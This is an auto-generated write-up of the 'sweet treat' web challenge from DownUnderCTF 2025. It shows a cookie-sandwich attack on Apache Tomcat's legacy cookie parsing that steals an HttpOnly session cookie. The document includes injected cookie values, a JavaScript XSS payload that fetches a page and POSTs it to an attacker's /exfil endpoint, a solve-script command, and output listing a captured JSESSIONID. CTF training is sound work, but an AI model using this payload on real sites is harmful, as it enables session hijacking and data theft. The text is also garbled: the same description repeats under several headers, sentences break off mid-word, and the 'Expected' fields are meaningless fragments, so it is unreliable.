# sweet treat

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-FEAE275B6872C6E4`
> Repository: downunderctf/Challenges_2025_Public
> Original path: web/sweet_treat/solve/WRITEUP.md
> Source: https://github.com/downunderctf/Challenges_2025_Public/blob/f423ae945ddb8370bbb4ca86c425dd8b9ed6a33b/web/sweet_treat/solve/WRITEUP.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `xss`
**Platform:** Challenges 2025 Public
**Difficulty:** 

## Description

The challenge is meant to demonstrate the existence and exploitation of a technique known as the "Cookie Sandwiching" attack, where an attacker is able to steal cookies even if they have the HttpOnly attribute set to true which is usually the reason why many XSS findings end up not having enough of an impact during Pentests or bug bounties. More about this type of vulnerability can be found here: Stealing HTTPOnly Cookies with the Cookie Sandwich Technique Bypassing WAFs with the Phantom Version Cookie If you want to just run the script instead its in the [#Script] section.

## Concept

The challenge is meant to demonstrate the existence and exploitation of a technique known as the "Cookie Sandwiching" attack, where an attacker is able to steal cookies even if they have the HttpOnly attribute set to true which is usually the reason why many XSS findings end up not having enough of an impact during Pentests or bug bounties. More about this type of vulnerability can be found here: Stealing HTTPOnly Cookies with the Cookie Sandwich Technique Bypassing WAFs with the Phantom Version Cookie If you want to just run the script instead its in the [#Script] section.

## Objective

Reproduce the documented solution for sweet treat and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Identification
- Identification (command 2)
- Identification (command 3)
- Exploitation

## Tools

python

## Phases

### analysis: Identification

Checking the Dockerfile reveals the image in use is a tomcat:9.0-jdk11 image. Apache tomcat uses a Legacy Cookie Processor by default in addition to the standard cookie processor to support older browsers/versions of cookies. More information on this can be found in Tomcat's documentation (Check for RFC 2109). Essentially, this allows an attacker to add cookies with the name $Version to downgrade the cookie versions to force the browser to utilise legacy cookie processor to read and operate on c

Documented artifact:

**Expected:** reveals the image in use is a tomcat:9.

### analysis: Identification (command 2)

Checking the Dockerfile reveals the image in use is a tomcat:9.0-jdk11 image. Apache tomcat uses a Legacy Cookie Processor by default in addition to the standard cookie processor to support older browsers/versions of cookies. More information on this can be found in Tomcat's documentation (Check for RFC 2109). Essentially, this allows an attacker to add cookies with the name $Version to downgrade the cookie versions to force the browser to utilise legacy cookie processor to read and operate on c

Documented artifact:
$Version=1; steal="; ; end=";

**Expected:** reveals the image in use is a tomcat:9.

### analysis: Identification (command 3)

Checking the Dockerfile reveals the image in use is a tomcat:9.0-jdk11 image. Apache tomcat uses a Legacy Cookie Processor by default in addition to the standard cookie processor to support older browsers/versions of cookies. More information on this can be found in Tomcat's documentation (Check for RFC 2109). Essentially, this allows an attacker to add cookies with the name $Version to downgrade the cookie versions to force the browser to utilise legacy cookie processor to read and operate on c

Documented artifact:
steal="JSESSIONID=XXXX; end="

**Expected:** reveals the image in use is a tomcat:9.

### exploitation: Exploitation

In order to properly exploit and steal the flag using cookie sandwiching we have confirmed the existence of pre-requisites: A place where the cookie is being reflected - In this case we can use the index.jsp page where language cookie is being read and printed. A way to set the cookies in a way where the cookie order allows us to capture the other user cookies inside another cookie's value - This can be done by assigning a longer path to the cookie. XSS vulnerability that will be used to do all

Documented artifact:

document.cookie = `$Version=1; path=/index.jsp;`;
document.cookie = `language="start; path=/index.jsp;`;
document.cookie = `end="; path=/`;
fetch("/index.jsp").then(function (res){return res.text();}).then(
function (html) {
    console.log("Sending exfil");
    fetch("http://:/exfil",
    {
        method: "POST",
        body: html.substring(0,135)
    });
});

### analysis: Script

Run the script by specifying the required parameters: Output:

```bash
python3 solve.py --lhost  --url http[s]:/// --lport
```

**Expected:** [+] Running HTTP Server on port %s to catch admin interaction 8002
[+] User registered and logged in successfully
[+] Injecting XSS payload into the admin page
[+] XSS payload sent, waiting for admin interaction...
{target_ip} - - [01/Jun/2025 13:33:44] "POST /exfil HTTP/1.1" 200 -
[+] XSS payload executed, received data:
[+] Flag:  <REDACTED_FLAG>
[+] JSESSIONID:  DFEF73BAC6CB76DC912732F24C35AF8A
[+] Data:  
<html lang=""start; JSESSIONID=<REDACTED_HASH>; flag=<REDACTED_FLAG>; end=
[+] Admin interaction detected, shutting down server...

## Source

- Repository: `downunderctf/Challenges_2025_Public`
- Path: `web/sweet_treat/solve/WRITEUP.md`
- Commit: `f423ae945ddb8370bbb4ca86c425dd8b9ed6a33b`
- URL: https://github.com/downunderctf/Challenges_2025_Public/blob/f423ae945ddb8370bbb4ca86c425dd8b9ed6a33b/web/sweet_treat/solve/WRITEUP.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
